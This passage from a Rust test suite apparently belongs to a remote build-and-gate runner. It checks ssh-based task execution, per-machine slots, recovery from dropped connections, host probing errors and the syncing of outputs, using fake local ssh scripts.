        let host = Some(GateHost { name: "box".into(), target: Ok("user@example.com".into()), ssh: ssh.clone(), base: base.map(Into::into) });
        let cmd = Some("GATE_DRY_RUN=1 sh scripts/gate-card.sh test".into());
        let (ok, out) = run_integrate_gates(&repo, &GateConfig { cmd, timeout: Duration::from_secs(60), plan: None, phase, extra_env: vec![], host });
        assert!(ok, "{out}");
        out
    };
    let card = || gate(GatePhase::Card, Some("main"));
    let reset = || {
        git(&repo, "reset -q --hard start");
        git(&repo, "clean -fdq");
    };
    let everything = |out: &str, why: &str| assert!(out.contains("mode=full") && out.contains("-- cargo nextest run --workspace --profile full") && !out.contains("[moe-gate-partial]"), "{why}: {out}");
    let only = |out: &str, crates: &str| assert!(out.contains("mode=changed") && out.contains(&format!("affected: {crates}\n")) && out.contains("--profile card") && !out.contains("[moe-gate-partial]"), "{out}");

    everything(&card(), "no change at all is a doubt");

    write("docs/a.md", "b");
    git(&repo, "commit -qam doc");
    write("docs/new.md", "not committed");
    let out = card();
    assert!(out.contains("mode=none") && out.contains("nothing to run") && !out.contains("+ cargo") && out.contains("[moe-gate-partial]"), "{out}");
    // The same card with no base, a base that is not there, one with no common history, and in the integrate phase.
    everything(&gate(GatePhase::Card, None), "no base");
    everything(&gate(GatePhase::Card, Some("nope")), "a base that does not exist");
    git(&repo, "checkout -q --orphan alien");
    git(&repo, "commit -qm alien");
    git(&repo, "checkout -q card");
    everything(&gate(GatePhase::Card, Some("alien")), "no common history");
    git(&repo, "branch -qD alien");
    everything(&gate(GatePhase::Integrate, Some("main")), "an integrate");

    reset();
    write("crates/low/src/lib.rs", "// changed, not committed\n");
    only(&card(), "high low");
    reset();
    write("crates/high/src/new.rs", "");
    only(&card(), "high");
    reset();
    std::fs::remove_file(repo.join("crates/other/src/extra.rs")).unwrap();
    only(&card(), "other");
    // A move counts on both sides, even when the new side is documentation.
    reset();
    std::fs::rename(repo.join("crates/other/src/extra.rs"), repo.join("docs/extra.md")).unwrap();
    only(&card(), "other");
    reset();
    std::fs::rename(repo.join("crates/other/src/extra.rs"), repo.join("crates/high/src/moved.rs")).unwrap();
    git(&repo, "add -A");
    git(&repo, "commit -qm move");
    only(&card(), "high other");

    reset();
    assert_eq!(git(&repo, "for-each-ref"), refs, "the commits made for the runs are in no ref here");
}

/// ADR 0134: a gate for another machine waits in that machine's queue and takes no gate slot or heavy slot of this one.
#[cfg(unix)]
#[test]
fn a_gate_on_another_machine_takes_no_slot_here() {
    use crate::orchestra::{heavy, run_in_heavy_slot};
    let queue = format!("remote-box-test-{}", std::process::id());
    let mut task = heavy::HeavyTask::new(crate::task_queue::Priority::Gate, None, "gate far");
    task.host = Some(("box".into(), queue.clone()));
    let rx = run_in_heavy_slot(task, None, None, || panic!("it asked for a gate slot"), move || {
        let mine = heavy::tasks().into_iter().find(|t| t.id == heavy::current()).unwrap();
        (Queue::named(&queue).held(), mine)
    });
    let (held, mine) = futures::executor::block_on(rx).unwrap();
    assert_eq!((held, mine.host.as_deref()), (1, Some("box")));
    let v = status::build(&[], &[mine], &[], (0, 2, 0), 0);
    assert_eq!((v.items[0].label.as_str(), v.remotes[0].name.as_str(), v.remotes[0].running), ("gate far · box", "box", 1));
}

/// A git repository and an `ssh` that runs its command on this machine with the "host"'s own home.
#[cfg(unix)]
fn fake_host(name: &str) -> (PathBuf, PathBuf, String) {
    use std::os::unix::fs::PermissionsExt as _;
    let d = std::env::temp_dir().join(format!("moe-rt-host-{name}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    let (repo, home, ssh) = (d.join("proj-a"), d.join("home"), d.join("ssh"));
    std::fs::create_dir_all(repo.join("sub")).unwrap();
    std::fs::create_dir_all(&home).unwrap();
    // A real ssh carries none of this process's environment over; a gate in slot 2 of a machine runs with its build-dir set (card MOE-1178).
    std::fs::write(&ssh, format!("#!/bin/sh\nunset CARGO_BUILD_BUILD_DIR\nwhile [ \"$1\" = -o ]; do shift 2; done\n[ \"$1\" = -- ] && shift\n# rsync asks as `-l user host`.\nif [ \"$1\" = -l ]; then to=\"$2@$3\"; shift 3; else to=$1; shift; fi\n[ \"$to\" = user@example.com ] || exit 255\nexport HOME='{0}'\ncd '{0}'\nexec /bin/sh -c \"$*\"\n", home.display())).unwrap();
    std::fs::set_permissions(&ssh, std::fs::Permissions::from_mode(0o755)).unwrap();
    git(&repo, "init -q -b main");
    (repo, home, ssh.display().to_string())
}

#[cfg(unix)]
fn git(repo: &Path, args: &str) -> String {
    let out = std::process::Command::new("git").args(["-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false"]).args(args.split(' ')).current_dir(repo).output().unwrap();
    assert!(out.status.success(), "git {args}: {}", String::from_utf8_lossy(&out.stderr));
    String::from_utf8_lossy(&out.stdout).into_owned()
}

#[cfg(unix)]
fn on_box(repo: &Path, ssh: &str, sub: &str, cmd: &str) -> std::process::Child {
    use std::process::Stdio;
    std::process::Command::new("/bin/sh").arg("-c").arg(format!("exec 2>&1\n{}", remote::script(ssh, "user@example.com", repo, Path::new(sub), cmd, None, 1))).current_dir(repo).stdin(Stdio::piped()).stdout(Stdio::piped()).spawn().unwrap()
}

/// Runs `cmd` to its end with stdin held open, as the runner does.
#[cfg(unix)]
fn run_on_box(repo: &Path, ssh: &str, sub: &str, cmd: &str) -> (Option<i32>, String) {
    use std::io::Read as _;
    let mut c = on_box(repo, ssh, sub, cmd);
    let stdin = c.stdin.take();
    let mut out = String::new();
    c.stdout.take().unwrap().read_to_string(&mut out).unwrap();
    let code = c.wait().unwrap().code();
    drop(stdin);
    (code, out)
}

#[cfg(unix)]
#[test]
fn the_host_gets_the_exact_working_tree_and_keeps_its_build_cache() {
    let (repo, home, ssh) = fake_host("tree");
    for (f, text) in [(".gitignore", "target\n.env\n"), ("kept", "old"), ("gone", "x"), ("sub/it's", "s")] {
        std::fs::write(repo.join(f), text).unwrap();
    }
    git(&repo, "add -A");
    git(&repo, "commit -qm first");
    let (code, out) = run_on_box(&repo, &ssh, "sub", "cat \"it's\"; mkdir -p ../target; echo warm > ../target/cache; echo junk > ../junk; exit 7");
    assert_eq!((code, out.as_str()), (Some(7), "s"), "the command's own exit code and output, in its folder");
    // Changed, removed, new and ignored files, none of them staged.
    std::fs::write(repo.join("kept"), "new").unwrap();
    std::fs::remove_file(repo.join("gone")).unwrap();
    std::fs::write(repo.join("untracked"), "u").unwrap();
    std::fs::write(repo.join(".env"), "SECRET").unwrap();
    let before = (git(&repo, "status --porcelain"), git(&repo, "for-each-ref"));
    let (code, out) = run_on_box(&repo, &ssh, "", "cat kept untracked target/cache; ls -A; git log --format=%an%s");
    assert_eq!(code, Some(0), "{out}");
    assert!(out.starts_with("newuwarm\n"), "{out}");
    for absent in ["gone", "junk", ".env"] {
        assert!(!out.lines().any(|l| l == absent), "{absent} is not there: {out}");
    }
    assert!(out.ends_with("moemoe run_task\n"), "one commit, no history and no name of the user: {out}");
    assert_eq!((git(&repo, "status --porcelain"), git(&repo, "for-each-ref")), before, "the user's index and refs are as they were");
    assert!(home.join(".cache/moe/tasks").is_dir());
}

#[cfg(unix)]
#[test]
fn closing_the_link_stops_the_command_on_the_host() {
    let (repo, home, ssh) = fake_host("stop");
    std::fs::write(repo.join("a"), "a").unwrap();
    let pid_file = home.join("pid");
    let mut c = on_box(&repo, &ssh, "", "sleep 300 & echo $! > ~/pid.tmp; mv ~/pid.tmp ~/pid; wait");
    let t = Instant::now();
    while !pid_file.exists() {
        assert!(t.elapsed() < Duration::from_secs(20), "the command never started");
        std::thread::sleep(Duration::from_millis(20));
    }
    let pid: u32 = std::fs::read_to_string(&pid_file).unwrap().trim().parse().unwrap();
    assert!(alive(pid));
    drop(c.stdin.take());
    let status = c.wait().unwrap();
    assert!(!status.success());
    let t = Instant::now();
    while alive(pid) {
        assert!(t.elapsed() < Duration::from_secs(10), "the command's child outlived the link");
        std::thread::sleep(Duration::from_millis(20));
    }
}

/// The processes that have this folder in their command: the `ssh`s of a run.
#[cfg(unix)]
fn cut_the_line(ssh: &str) {
    let _ = std::process::Command::new("pkill").args(["-KILL", "-f", &format!("{ssh}.*moe [0-9]+$")]).status();
}

/// Card MOE-1035: a short fall of the line ended a test there. Now the run goes on, and what it said meanwhile comes when the line is back.
#[cfg(unix)]
#[test]
fn a_run_outlives_the_fall_of_its_line_and_nothing_it_said_is_lost_or_said_twice() {
    use std::io::Read as _;
    let (repo, home, ssh) = fake_host("falls");
    // This one waits for its command, so that it is there to be killed.
    let text = std::fs::read_to_string(&ssh).unwrap().replace("\nexec /bin/sh", "\n/bin/sh");
    std::fs::write(&ssh, text).unwrap();
    std::fs::write(repo.join("a"), "a").unwrap();
    let mut c = on_box(&repo, &ssh, "", "echo $$ >~/runs; for n in 1 2 3 4 5 6 7 8 9; do echo line $n; sleep 0.3; done; exit 7");
    let stdin = c.stdin.take();
    let t = Instant::now();
    while !home.join("runs").exists() {
        assert!(t.elapsed() < Duration::from_secs(20), "it never started");
        std::thread::sleep(Duration::from_millis(20));
    }
    for _ in 0..2 {
        std::thread::sleep(Duration::from_millis(400));
        cut_the_line(&ssh);
    }
    let mut out = String::new();
    c.stdout.take().unwrap().read_to_string(&mut out).unwrap();
    assert_eq!(c.wait().unwrap().code(), Some(7), "{out}");
    drop(stdin);
    let said: Vec<&str> = out.lines().filter(|l| l.starts_with("line ")).collect();
    assert_eq!(said, (1..=9).map(|n| format!("line {n}")).collect::<Vec<_>>(), "{out}");
    assert_eq!(out.matches("the line fell").count(), 1, "said once: {out}");
}

/// The same with a real `ssh`: `MOE_TRY_HOST=user@host cargo nextest run -p moe-host --run-ignored only -E 'test(over_a_real_line)'`.
#[cfg(unix)]
#[test]
#[ignore = "it needs a machine of the person's"]
fn a_run_outlives_the_fall_over_a_real_line() {
    use std::io::{BufRead as _, BufReader};
    let host = std::env::var("MOE_TRY_HOST").expect("MOE_TRY_HOST");
    let (repo, _, _) = fake_host("real");
    std::fs::write(repo.join("a"), "a").unwrap();
    let line = remote::script("ssh", &host, &repo, Path::new(""), "for n in $(seq 40); do echo line $n; sleep 0.3; done; exit 7", None, 1);
    let mut c = std::process::Command::new("/bin/sh").arg("-c").arg(format!("exec 2>&1\n{line}")).current_dir(&repo).stdin(std::process::Stdio::piped()).stdout(std::process::Stdio::piped()).spawn().unwrap();
    let (stdin, mut out) = (c.stdin.take(), String::new());
    for said in BufReader::new(c.stdout.take().unwrap()).lines() {
        let said = said.unwrap();
        if ["line 8", "line 24"].contains(&said.as_str()) {
            let _ = std::process::Command::new("pkill").args(["-KILL", "-f", &format!("ssh .*runs/{}.*moe [0-9]+$", slug(&repo))]).status();
        }
        out += &format!("{said}\n");
    }
    let code = c.wait().unwrap().code();
    drop(stdin);
    let there = format!("rm -rf .cache/moe/tasks/{0} .cache/moe/runs/{0}", slug(&repo));
    let _ = std::process::Command::new("ssh").args(["-o", "BatchMode=yes", &host, &there]).status();
    println!("{out}");
    let said: Vec<&str> = out.lines().filter(|l| l.starts_with("line ")).collect();
    assert_eq!((code, said), (Some(7), (1..=40).map(|n| format!("line {n}")).collect::<Vec<_>>().iter().map(String::as_str).collect()), "{out}");
    assert!(out.contains("the line fell"), "{out}");
}

/// Nobody comes back: the host stops it by itself. And a new run in the same folder does not find the old one at work.
#[cfg(unix)]
#[test]
fn a_run_nobody_follows_is_stopped_by_the_host_or_by_the_next_one() {
    let (repo, home, ssh) = fake_host("alone");
    std::fs::write(repo.join("a"), "a").unwrap();
    let start = |mark: &str| {
        let mut c = on_box(&repo, &ssh, "", &format!("sleep 300 & echo $! > ~/{mark}.tmp; mv ~/{mark}.tmp ~/{mark}; wait"));
        let (stdin, t) = (c.stdin.take(), Instant::now());
        while !home.join(mark).exists() {
            assert!(t.elapsed() < Duration::from_secs(20), "it never started");
            std::thread::sleep(Duration::from_millis(20));
        }
        let pid: u32 = std::fs::read_to_string(home.join(mark)).unwrap().trim().parse().unwrap();
        (c, stdin, pid)
    };
    let gone = |pid: u32, within: u64| {
        let t = Instant::now();
        while alive(pid) {
            assert!(t.elapsed() < Duration::from_secs(within), "it is still there");
            std::thread::sleep(Duration::from_millis(50));
        }
    };
    // Killed at once with all it started here, as this computer going away.
    let (mut c, stdin, first) = start("first");
    let _ = std::process::Command::new("pkill").args(["-KILL", "-P", &c.id().to_string()]).status();
    c.kill().unwrap();
    c.wait().unwrap();
    cut_the_line(&ssh);
    assert!(alive(first), "it goes on for a while");
    let (mut c2, stdin2, second) = start("second");
    assert!(!alive(first), "the next one stopped it");
    c2.kill().unwrap();
    c2.wait().unwrap();
    cut_the_line(&ssh);
    drop((stdin, stdin2));
    gone(second, 40);
}

// ---- a computer of the account (card MOE-1385) ----

#[test]
fn a_computer_of_the_account_is_reached_by_this_program_and_never_by_ssh() {
    let target = remote::target_of("-aB_9");
    assert_eq!((remote::id_of(&target), remote::id_of("user@example.com"), remote::id_of("box")), (Some("-aB_9"), None, None));
    let p = project("account-script", "");
    let there = remote::script("ssh", &target, &p, Path::new(""), "true", None, 1) + &remote::fetch("ssh", &target, &p, 1, &["out".into()]);
    assert!(!there.contains("BatchMode") && there.matches("task-line").count() == 3, "{there}");
    assert!(there.contains("GIT_SSH_VARIANT=simple GIT_SSH_COMMAND="), "{there}");
    let by_ssh = remote::script("ssh", "user@example.com", &p, Path::new(""), "true", None, 1);
    assert!(!by_ssh.contains("task-line") && !by_ssh.contains("GIT_SSH_VARIANT"));
}

/// The devbox was in both lists, as two computers.
#[test]
fn a_computer_in_both_lists_is_there_once_with_the_address_the_person_gave() {
    let dir = crate::settings::data_dir();
    std::fs::create_dir_all(dir.join("task-host-names")).unwrap();
    std::fs::write(remote::hosts_path(), "oficina = \"user@example.com\"\n").unwrap();
    std::fs::write(dir.join("task-host-names/oficina"), "moe-probe\nVps-1.local\n").unwrap();
    let of = |id: &str, host: &str| remote::OfAccount { id: id.into(), host: host.into(), name: host.into() };
    remote::set_of_account(vec![of("x1", "vps-1"), of("x2", "mac")]);
    let all = remote::places();
    let names = || (["oficina", "mac"].map(remote::called), ["x1", "x2"].map(|id| remote::title_of(id).unwrap()));
    assert_eq!(names(), (["oficina", "mac"].map(String::from), ["oficina", "mac"].map(String::from)), "one name for each, everywhere");
    // Card MOE-1415: the person gives each a name, and the tasks go on knowing them as before.
    remote::renamed("x1", "Devbox SP");
    remote::renamed("x2", "Mac da Ana");
    assert_eq!(names(), (["Devbox SP", "Mac da Ana"].map(String::from), ["Devbox SP", "Mac da Ana"].map(String::from)));
    assert_eq!(remote::places().unwrap(), *all.as_ref().unwrap());
    remote::set_of_account(vec![]);
    let alone = remote::places();
    // In no account the name is of this computer.
    assert_eq!(remote::called("oficina"), "oficina");
    remote::call("oficina", "Devbox do João").unwrap();
    assert_eq!(remote::called("oficina"), "Devbox do João");
    assert!(remote::call("../x", "y").is_err());
    std::fs::remove_dir_all(dir.join("task-host-labels")).unwrap();
    std::fs::remove_file(remote::hosts_path()).unwrap();
    assert_eq!(all.unwrap().into_iter().collect::<Vec<_>>(), [("mac".into(), remote::target_of("x2")), ("oficina".into(), "user@example.com".into())]);
    assert_eq!(alone.unwrap().len(), 1, "out of the account");
}

/// By a task that ran there, and not by a connection of its own before.
#[cfg(unix)]
#[test]
fn what_a_machine_calls_itself_is_learnt_once_and_joins_the_two_lists() {
    let (_, _, ssh) = fake_host("host-name");
    *remote::FAKE_SSH.lock().unwrap_or_else(std::sync::PoisonError::into_inner) = Some(ssh);
    let called = String::from_utf8(std::process::Command::new("hostname").output().unwrap().stdout).unwrap().trim().to_string();
    std::fs::create_dir_all(crate::settings::data_dir()).unwrap();
    std::fs::write(remote::hosts_path(), "box = \"user@example.com\"\n").unwrap();
    remote::set_of_account(vec![remote::OfAccount { id: "x1".into(), host: called.clone(), name: called.clone() }]);
    let before = remote::places().unwrap().len();
    remote::learn_name("box", "user@example.com");
    let after = remote::places().unwrap();
    remote::set_of_account(vec![]);
    std::fs::remove_file(remote::hosts_path()).unwrap();
    assert_eq!((before, after.into_keys().collect::<Vec<_>>()), (2, vec!["box".into()]), "{called}");
}

// ---- more than one slot on a machine (card MOE-1167) ----

#[test]
fn only_a_slot_after_the_first_has_its_own_folder_and_build_dir() {
    let p = project("slot-script", "");
    let script = |slot| remote::script("ssh", "user@example.com", &p, Path::new(""), "true", None, slot);
    let (one, two, dir) = (script(1), script(2), format!(".cache/moe/tasks/{}", slug(&p)));
    assert!(one.contains(&dir) && !one.contains(&format!("{dir}-")) && !one.contains("BUILD_BUILD_DIR"), "{one}");
    assert!(two.contains("export CARGO_BUILD_BUILD_DIR=\"$HOME/.cargo/shared-build-2\""), "{two}");
    assert_eq!(two.matches(&dir).count(), two.matches(&format!("{dir}-2")).count(), "nothing of slot 2 touches the first folder: {two}");
}

#[cfg(unix)]
#[test]
fn a_project_has_one_slot_on_a_machine_until_the_user_gives_it_more() {
    let p = project("slot-setting", "");
    assert_eq!((remote::slots(&p, "box"), remote::MAX_SLOTS), (1, 8));
    remote::set_slots(&p, "box", 2);
    assert_eq!((remote::slots(&p, "box"), remote::slots(&p, "other")), (2, 1), "per project and machine");
    assert_eq!(Queue::named(&remote::queue_name("box", &p)).cap(), Some(2), "the runners, processes of their own, read it there");
}

/// Runs `cards` at once on the fake machine with `slots` slots, as the runner does. Each says where it is, and waits until `together` of them
/// have started; it fails when it finds another in its folder.
#[cfg(unix)]
fn runs_there(name: &str, slots: usize, cards: [i64; 2], together: usize) -> (Vec<(Record, String)>, PathBuf, String) {
    let (repo, home, ssh) = fake_host(name);
    *remote::FAKE_SSH.lock().unwrap() = Some(ssh);
    std::fs::create_dir_all(repo.join(".moe")).unwrap();
    let cmd = format!("mkdir ~/$(basename $PWD).busy || exit 9; touch ~/started-$$; n=0; while [ $(ls ~ | grep -c started-) -lt {together} ]; do n=$((n+1)); [ $n -lt 400 ] || exit 8; sleep 0.05; done; echo at=$(basename $PWD) build=$CARGO_BUILD_BUILD_DIR; sleep 0.3; rmdir ~/$(basename $PWD).busy");
    std::fs::write(repo.join(".moe/tasks.toml"), format!("[[task]]\nname = \"t\"\ncmd = \"{cmd}\"\nqueue = \"test\"\non = \"box\"\n")).unwrap();
    remote::set_slots(&repo, "box", slots);
    let runs: Vec<Record> = cards
        .iter()
        .map(|c| {
            let r = prepare_with(&Ask { card: Some(*c), ..ask(&repo, "t", "") }, &[], None, box_hosts).unwrap();
            write_record(&r).unwrap();
            let path = record_path(&r).display().to_string();
            std::thread::Builder::new().name("moe-task-run".into()).spawn(move || runner::main(&[path])).unwrap();
            r
        })
        .collect();
    let mut ended: Vec<(Record, String)> = runs
        .iter()
        .map(|r| {
            let r = wait_for(r, "the end", |x| x.state.ended());
            let log = std::fs::read_to_string(&r.log).unwrap();
            assert_eq!(r.state, State::Done, "{log}");
            (r, log)
        })
        .collect();
    ended.sort_by_key(|(r, _)| r.slot);
    (ended, home, slug(&repo))
}

#[cfg(unix)]
#[test]
fn runs_of_a_project_share_a_machine_only_in_different_slots() {
    // Two slots, two cards: at the same time, each in its own folder with its own build-dir.
    let (two, home, slug) = runs_there("slots-two", 2, [71, 72], 2);
    assert_eq!(two.iter().map(|(r, _)| r.slot).collect::<Vec<_>>(), [Some(1), Some(2)]);
    assert!(two[0].1.contains(&format!("at={slug} build=\n")), "{}", two[0].1);
    assert!(two[1].1.contains(&format!("at={slug}-2 build={}/.cargo/shared-build-2\n", home.display())), "{}", two[1].1);
    // Two slots, one card: one after the other.
    let apart = |ended: &[(Record, String)]| {
        let mut t: Vec<_> = ended.iter().map(|(r, _)| (r.started.unwrap(), r.ended.unwrap())).collect();
        t.sort_unstable();
        assert!(t[0].1 <= t[1].0, "{t:?}");
        assert!(ended.iter().all(|(r, log)| r.slot == Some(1) && log.contains(" build=\n")), "{ended:?}");
    };
    let (same, ..) = runs_there("slots-card", 2, [73, 73], 1);
    apart(&same);
    // One slot, two cards: as before, one after the other in the only folder.
    let (one, ..) = runs_there("slots-one", 1, [74, 75], 1);
    apart(&one);
    *remote::FAKE_SSH.lock().unwrap() = None;
}

/// Two gates of a project hold two slots there and each runs in its slot's folder; a gate waits for the card's own run.
#[cfg(unix)]
#[test]
fn gates_take_the_slots_of_a_machine_and_one_card_takes_one() {
    use crate::orchestra::{GateConfig, GateHost, GatePhase, run_in_heavy_slot, run_integrate_gates};
    let (repo, home, ssh) = fake_host("slots-gates");
    remote::set_slots(&repo, "box", 2);
    let queue = remote::queue_name("box", &repo);
    let gate = |card: i64| {
        let (repo, ssh) = (repo.clone(), ssh.clone());
        let mut task = HeavyTask::new(Priority::Gate, Some(card), "gate far");
        task.host = Some(("box".into(), queue.clone()));
        run_in_heavy_slot(task, None, None, || {}, move || {
            let host = Some(GateHost { name: "box".into(), target: Ok("user@example.com".into()), ssh, base: None });
            let cmd = "touch ~/gate-$$; n=0; while [ $(ls ~ | grep -c gate-) -lt 2 ]; do n=$((n+1)); [ $n -lt 400 ] || exit 8; sleep 0.05; done; echo at=$(basename $PWD) build=$CARGO_BUILD_BUILD_DIR";
            let mine = heavy::tasks().into_iter().find(|t| t.id == heavy::current()).unwrap();
            let r = run_integrate_gates(&repo, &GateConfig { cmd: Some(cmd.into()), timeout: Duration::from_secs(60), plan: None, phase: GatePhase::Card, extra_env: vec![], host });
            assert!(r.0, "{}", r.1);
            (mine, r.1)
        })
    };
    // Card 81 has a run there: its gate waits outside the line, and card 82's is not held up by it.
    let q = Queue::named(&queue);
    let run = q.try_card(81).unwrap().unwrap();
    let first = gate(81);
    let t = Instant::now();
    while heavy::task_of(81).map(|t| t.phase) != Some(heavy::Phase::Waiting(heavy::Wait::Machine(crate::task_queue::Hold::Behind { ahead: 1, head: None }))) {
        assert!(t.elapsed() < Duration::from_secs(20), "{:?}", heavy::task_of(81));
        std::thread::sleep(Duration::from_millis(5));
    }
    assert!(q.line().is_empty());
    let second = gate(82);
    while q.held() == 0 {
        assert!(t.elapsed() < Duration::from_secs(20), "card 82's gate never started");
        std::thread::sleep(Duration::from_millis(5));
    }
    drop(run);
    let ((one, out1), (two, out2)) = futures::executor::block_on(async { (first.await.unwrap(), second.await.unwrap()) });
    // 82 started first, so it has the first slot.
    assert_eq!((two.slot, one.slot), (Some(1), Some(2)));
    assert!(out2.contains(&format!("at={} build=\n", slug(&repo))), "{out2}");
    assert!(out1.contains(&format!("at={}-2 build={}/.cargo/shared-build-2\n", slug(&repo), home.display())), "{out1}");
    // The status names the machine's slots and each gate's.
    let v = status::build(&[], &[one, two], &[(queue, 2, 2, 0)], (0, 2, 0), 0);
    let text = status::text(&v, &[], "now");
    assert!(text.contains("box (remote): 2/2 running · 0 waiting") && text.contains("gate far · box (slot 1)") && text.contains("gate far · box (slot 2)"), "{text}");
}

// ---- testing a machine (card #917) ----

/// A fake `ssh` that runs `body` as a shell script.
#[cfg(unix)]
fn probe_with(name: &str, body: &str, limit: Duration) -> Result<remote::Probe, remote::ProbeError> {
    use std::os::unix::fs::PermissionsExt as _;
    let d = std::env::temp_dir().join(format!("moe-rt-probe-{name}-{}", std::process::id()));
    std::fs::create_dir_all(&d).unwrap();
    let ssh = d.join("ssh");
    std::fs::write(&ssh, format!("#!/bin/sh\n{body}\n")).unwrap();
    std::fs::set_permissions(&ssh, std::fs::Permissions::from_mode(0o755)).unwrap();
    let r = remote::probe(&ssh.display().to_string(), "user@example.com", limit);
    let _ = std::fs::remove_dir_all(&d);
    r
}

#[cfg(unix)]
#[test]
fn a_test_asks_with_no_password_and_reads_the_tools_and_the_space() {
    let long = Duration::from_secs(20);
    // The script it sends really runs, behind the options a task uses.
    let r = probe_with("real", "case \"$*\" in *BatchMode=yes*ConnectTimeout=*user@example.com*) ;; *) exit 255 ;; esac\nfor last; do :; done\nexec /bin/sh -c \"$last\"", long).unwrap();
    assert!(r.git && r.free.is_some_and(|b| b > 0), "{r:?}");
    let r = probe_with("greeting", "echo Welcome; echo moe-probe; echo moe-cargo; echo 'moe-free 2048'", long).unwrap();
    assert_eq!(r, remote::Probe { git: false, cargo: true, free: Some(2048 * 1024) });
    let r = probe_with("no-df", "echo moe-probe; echo 'moe-free '", long).unwrap();
    assert_eq!(r.free, None);
}

#[cfg(unix)]
#[test]
fn a_test_that_fails_says_which_kind_and_never_hangs() {
    use remote::ProbeError as E;
    let long = Duration::from_secs(20);
    for (n, (said, want)) in [
        ("user@example.com: Permission denied (publickey,password).", E::Login),
        ("Host key verification failed.", E::NewHost),
        ("@ WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED! @\nHost key verification failed.", E::HostChanged),
        ("ssh: Could not resolve hostname example.com: unknown", E::Address),
        ("ssh: connect to host example.com port 22: Operation timed out", E::TimedOut),
        ("ssh: connect to host example.com port 22: Connection refused", E::Unreachable),
        ("first\nsomething else\n", E::Other("something else".into())),
    ]
    .into_iter()
    .enumerate()
    {
        assert_eq!(probe_with(&format!("fail-{n}"), &format!("cat >&2 <<'X'\n{said}\nX\nexit 255"), long), Err(want), "{said}");
    }
    assert_eq!(probe_with("no-bash", "echo 'bash: not found' >&2; exit 127", long), Err(E::Shell));
    let t = Instant::now();
    assert_eq!(probe_with("slow", "exec sleep 60", Duration::from_millis(300)), Err(E::TimedOut));
    assert!(t.elapsed() < Duration::from_secs(20));
    assert!(matches!(remote::probe("/nonexistent/ssh", "user@example.com", long), Err(E::NoSsh(_))));
}

#[cfg(unix)]
#[test]
fn a_remote_run_names_its_machine_in_the_view() {
    let p = project("view-host", "[[task]]\nname = \"build\"\ncmd = \"true\"\n");
    let mut a = ask(&p, "build", "");
    let here = prepare_with(&a, &[], None, box_hosts).unwrap();
    assert_eq!(status::run_item(&here, here.created).host, None);
    a.on = Some("box".into());
    let there = prepare_with(&a, &[], None, box_hosts).unwrap();
    assert_eq!(status::run_item(&there, there.created).host.as_deref(), Some("box"));
    // It is counted on its machine, not in this one's queues or in "other sessions".
    let v = status::build(std::slice::from_ref(&there), &[], &[], (0, 2, 0), there.created);
    assert_eq!(v.queues, vec![]);
    assert_eq!(v.remotes.iter().map(|m| (m.name.as_str(), m.running, m.waiting)).collect::<Vec<_>>(), [("box", 0, 1)]);
    assert_eq!(v.for_session(Some("someone-else"), None).1, 0);
    assert!(status::text(&v, &[there], "now").contains("box (remote): 0/1 running · 1 waiting"));
}

/// A git project on a fake host, with `mac-build` (brings target/mac-build back) and `bundle` (needs it, always here).
#[cfg(unix)]
fn needs_project(name: &str, build: &str) -> PathBuf {
    let (repo, _home, ssh) = fake_host(name);
    std::fs::create_dir_all(repo.join(".moe")).unwrap();
    let tasks = format!(
        "[[task]]\nname = \"mac-build\"\nqueue = \"other\"\ncmd = \"{build}\"\noutputs = [\"target/mac-build\"]\n\n[[task]]\nname = \"bundle\"\nqueue = \"other\"\non = \"local\"\nneeds = \"mac-build\"\ncmd = \"echo prebuilt=$MOE_PREBUILT | cat target/mac-build/where - > bundled\"\n"
    );
    std::fs::write(repo.join(".moe/tasks.toml"), tasks).unwrap();
    std::fs::write(repo.join(".gitignore"), "target/\nbundled\n").unwrap();
    std::fs::create_dir_all(crate::settings::data_dir()).unwrap();
    std::fs::write(remote::hosts_path(), "box = \"user@example.com\"\n").unwrap();
    *remote::FAKE_SSH.lock().unwrap_or_else(std::sync::PoisonError::into_inner) = Some(ssh);
    repo
}

const BUILD: &str = "mkdir -p target/mac-build && echo built-${MOE_LOCAL_TOP:+away} > target/mac-build/where";

/// Card MOE-1174: the needed task follows the project's environment and its outputs come back; the one that needs it runs here.
#[cfg(unix)]
#[test]
fn a_needed_task_goes_to_the_project_s_machine_and_its_outputs_come_back() {
    let _l = crate::orchestra::queue_test_lock();
    let repo = needs_project("needs-remote", BUILD);
    crate::orchestra::set_environment(&repo, Some("box"));
    let r = start(&ask(&repo, "bundle", ""), &[]).unwrap();
    let done = wait_for(&r, "the end", |x| x.state.ended());
    let needed = read_record(&record_path(done.needed.as_deref().unwrap())).unwrap();
    assert_eq!((done.state, needed.state, needed.remote(), done.remote()), (State::Done, State::Done, Some("box"), None), "{}", std::fs::read_to_string(&needed.log).unwrap_or_default());
    assert_eq!(std::fs::read_to_string(repo.join("bundled")).unwrap(), "built-away\nprebuilt=1\n");
}

/// Cards MOE-1174 and MOE-1167: a run in the second slot brings its outputs back from that slot's folder.
#[cfg(unix)]
#[test]
fn outputs_come_back_from_the_folder_of_the_slot_the_run_held() {
    let _l = crate::orchestra::queue_test_lock();
    let repo = needs_project("needs-slot", "mkdir -p target/mac-build && basename $(pwd) > target/mac-build/where");
    crate::orchestra::set_environment(&repo, Some("box"));
    remote::set_slots(&repo, "box", 2);
    // Something else holds the first slot.
    let q = Queue::named(&remote::queue_name("box", &repo));
    let first = q.enqueue(Priority::Worker, "other", None).unwrap().wait(Duration::from_millis(10), || 2, |_| Ok(()), |_| {}, || false).unwrap();
    let r = start(&ask(&repo, "bundle", ""), &[]).unwrap();
    let done = wait_for(&r, "the end", |x| x.state.ended());
    drop(first);
    let needed = read_record(&record_path(done.needed.as_deref().unwrap())).unwrap();
    assert_eq!((done.state, needed.slot), (State::Done, Some(2)), "{}", std::fs::read_to_string(&needed.log).unwrap_or_default());
    assert_eq!(std::fs::read_to_string(repo.join("bundled")).unwrap(), format!("{}-2\nprebuilt=1\n", slug(&repo)));
}

#[cfg(unix)]
#[test]
fn without_a_machine_the_needed_task_runs_here_and_an_unlisted_one_refuses() {
    let _l = crate::orchestra::queue_test_lock();
    let repo = needs_project("needs-local", BUILD);
    let r = start(&ask(&repo, "bundle", ""), &[]).unwrap();
    assert_eq!(wait_for(&r, "the end", |x| x.state.ended()).state, State::Done);
    assert_eq!(std::fs::read_to_string(repo.join("bundled")).unwrap(), "built-\nprebuilt=1\n");
    crate::orchestra::set_environment(&repo, Some("ghost"));
